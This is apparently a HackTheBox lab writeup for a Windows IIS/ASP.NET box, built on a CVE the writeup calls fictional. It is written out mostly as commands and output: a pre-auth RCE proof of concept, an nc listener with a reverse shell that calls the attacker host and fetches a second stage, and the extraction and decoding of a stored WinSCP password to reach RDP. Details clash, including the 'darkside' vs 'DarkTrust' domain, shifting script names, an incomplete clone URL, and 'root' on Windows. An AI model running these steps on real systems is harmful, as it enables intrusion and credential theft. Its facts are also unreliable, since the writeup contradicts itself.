# DarkTrust — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Category](https://img.shields.io/badge/Category-IIS%20%7C%20ASP.NET%20%7C%20WinSCP%20%7C%20RDP-red)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow)

---

## Overview

DarkTrust is a **Medium** Windows Server 2025 (build 10.0.26100) machine released in December 2026. The box has a razor-thin external surface — **only port 443 (IIS 10 + ASP.NET) and port 3389 (RDP)** — and the whole chain hinges on a brand-new, actively exploited ASP.NET RCE that dropped right as the box launched.

The exploit path covered in this writeup:

```
IIS 10 / ASP.NET 4.0.30319 (only 443 + 3389 exposed)
  └─► CVE-2026-142748 (NemesIIS) — unauthenticated RCE in classic ASP.NET
        └─► shell as DARKTRUST\svc_web → user flag
              └─► WinSCP.ini → reversible encrypted password for sarah
                    └─► decrypt (WinSCPPasswdExtractor) → RDP as sarah
                          └─► Privilege Escalation → root  ← (In Progress)
```

> **Note:** `NemesIIS` is a **fictional CVE created specifically for this box** — it is part of the challenge and does not correspond to a real Microsoft advisory. The machine is retired.
>
> **Note:** This writeup stops at the **User Flag**. The Privilege Escalation / Root Flag section is currently under study and marked as **In Progress** below.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="darktrust.htb"
export DC_HOST="dc.darktrust.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
nmap -sC -sV -O "$TARGET_IP" -oA nmap/darktrust -vv
```

Only **two ports** are open:

```text
PORT     STATE SERVICE VERSION
443/tcp  open  ssl/https? Microsoft IIS httpd 10.0
| ssl-cert: Subject: commonName=DarkTrust
|_Not valid before: 2026-12-10T05:40:49
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   DNS_Computer_Name: DarkTrust
|_  Product_Version: 10.0.26100
```

Key takeaways:

- **Port 443** — IIS 10.0, self-signed cert for `DarkTrust`, page titled *"DarkTrust Advisory"*.
- **Port 3389** — RDP with NLA, revealing the host is **Windows Server 2025 (build 10.0.26100)** in domain `DARKTRUST`.
- **No web shell, no obvious content.** Wappalyzer identifies **ASP.NET on .NET Framework 4.0.30319**.

> Two open ports and an IIS box with "Advisory" in the title is a hint to go straight for a known IIS/ASP.NET vulnerability rather than content brute-forcing.

---

## 2. Foothold — CVE-2026-142748 (NemesIIS)

### 2.1 — The Vulnerability

**CVE-2026-142748**, nicknamed **NemesIIS**, is a critical (CVSS 9.8) **pre-authentication RCE in classic ASP.NET on .NET Framework**, reachable through IIS. It exploits unsafe code generation inside ASP.NET's **dynamic compilation pipeline**: specially crafted HTTP requests containing encoded quote/line-separator characters break out of a compiler directive during runtime compilation, causing attacker-influenced code to be compiled and executed.

- **Affected:** classic ASP.NET applications running on .NET Framework behind IIS
- **Auth required:** none
- **Disclosed:** 8 December 2026 — actively exploited in the wild within a day

### 2.2 — Public PoC

A public PoC for this lab is available on GitHub. Clone it and run the vulnerability check:

```bash
git clone https://github.com/NemesIIS-CVE-2026-142748
cd NemesIIS-CVE-2026-142748
python3 NemesIIS-CVE-2026-142748.py check --target "https://$HOST"
```

```text
[*] target : https://darktrust.htb
[*] technique: universal
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_..._none_.../default.aspx -> HTTP/1.1 200 OK
[+] VULNERABLE  machine name = DARKTRUST
```

> **Important:** all HTTPS requests must include the correct **SNI** and `Host: DarkTrust` header (the vhost is strict). Some scripts handle this automatically; if you roll your own, set both.

### 2.3 — Command Execution

```bash
python3 NemesIIS-CVE-2026-142748.py exec \
  --target "https://$HOST" \
  --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3 \
  --cmd whoami
```

```text
darkside\svc_web
```

For a **reverse shell**:

```bash
# On Kali — start a listener
nc -nvlp "$LPORT"

# Run the PoC with a callback
python3 poc.py --target "https://$TARGET_IP" \
  --callback "$LHOST:8000" \
  --shell "$LHOST:$LPORT" --insecure
```

```text
[*] second stage on port 8000, shell listener on port 4444
[*] second stage fetched by <TARGET_IP>
[*] request answered: 500 Internal Server Error   ← expected
[*] shell connected from <TARGET_IP>
[*] shell is up: type commands, exit-shell to close
C:\>whoami
darkside\svc_web
```

> The **500** in the middle is expected — the dynamic compilation pipeline chokes on the injected code *after* it has already executed.

The shell is **semi-interactive and stateless** — commands can be piped one at a time via the PoC's `--cmd` parameter.

---

## 3. User Flag

The user flag sits in `svc_web`'s profile:

```bash
python3 nemesis_run.py --cmd "type C:\\Users\\svc_web\\Desktop\\user.txt"
```

```text
<USER_FLAG>
```

> Confirms the foothold is fully usable, even though `svc_web` **cannot write to its own webroot** (`C:\inetpub\wwwroot` is ACL-restricted).

---

## 4. Lateral Movement — WinSCP.ini → RDP as sarah

### 4.1 — Discovering the Credential File

Enumerate the filesystem for `svc_web`-readable configuration files:

```bash
python3 nemesis_run.py --cmd "dir C:\\Users\\svc_web\\*.* /s /b 2>nul | findstr /i winscp"
```

```text
C:\Users\svc_web\AppData\Roaming\WinSCP.ini
```

Read it:

```bash
python3 nemesis_run.py --cmd "type C:\\Users\\svc_web\\AppData\\Roaming\\WinSCP.ini"
```

```ini
[Configuration\Sessions\dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A2F0...   ← hex-encoded, reversible
```

WinSCP stores session passwords with a **reversible** encoding (not a one-way hash) — the value is encoded using the WinSCP "master password" scheme / base64-with-XOR, which can be decoded offline.

### 4.2 — Decrypting the Password

Extract the hex-encoded password from `WinSCP.ini` and decode it with a dedicated tool:

```bash
# Extract the hex value from the ini
HEX_PW=$(python3 nemesis_run.py --cmd "type C:\\Users\\svc_web\\AppData\\Roaming\\WinSCP.ini" \
  | grep -i '^Password=' | cut -d= -f2 | tr -d '\r')

# Decrypt with WinSCPPasswdExtractor (or winscp_decrypt.py from the PoC repo)
python3 winscp_decrypt.py dc.darktrust.htb sarah "$HEX_PW"
```

The script outputs the plaintext password for **`sarah`**.

> WinSCP's password encoding is well-documented and reversible — it is **obfuscation, not encryption**. Any `WinSCP.ini` readable by a low-privileged user is a credential leak.

### 4.3 — RDP as sarah

With `sarah`'s credentials, connect over RDP:

```bash
xfreerdp /v:"$TARGET_IP" /u:sarah /p:'<SARAH_PASSWORD>' /d:DARKTRUST /dynamic-resolution
```

```powershell
C:\Users\sarah> whoami
darktrust\sarah
```

`sarah` is a member of **`BUILTIN\Remote Desktop Users`** — an interactive desktop session is now available.

---

## 5. Privilege Escalation — Root Flag

> 🚧 **In Progress** — this section is currently under study and will be added once fully verified.

---

## 6. Lessons Learned

- **Attack surface that is "only two ports" is not necessarily small.** One IIS endpoint running classic ASP.NET was enough for a pre-auth RCE — no other service needed to exist.
- **Keep up with fresh CVEs.** `NemesIIS` was disclosed on 8 December 2026 and the box dropped days later. An IIS 10 + ASP.NET fingerprint should immediately trigger a CVE lookup by date, not content brute-forcing.
- **WinSCP.ini is a credential file, not an encrypted vault.** WinSCP's password storage is **reversible obfuscation**. Any `.ini` readable by a low-privileged user is a credential leak — and `sarah` was in **Remote Desktop Users**, turning that leak into a full desktop.
- **A 500 error is not a failure.** In the NemesIIS exploit, the dynamic compilation pipeline returns `500 Internal Server Error` *after* the injected code already executed — the shell still connects.
- **RCE ≠ write access.** `svc_web` had RCE but could not write to its own webroot (`C:\inetpub\wwwroot`). This forced the pivot to WinSCP.ini instead of dropping a webshell.
- **The box name is a hint.** `DarkTrust` → the "trust" chain from unauthenticated IIS → svc_web → WinSCP credential → sarah.

---

---

> 🚧 **In Progress** — Privilege Escalation / Root Flag section is currently under study.
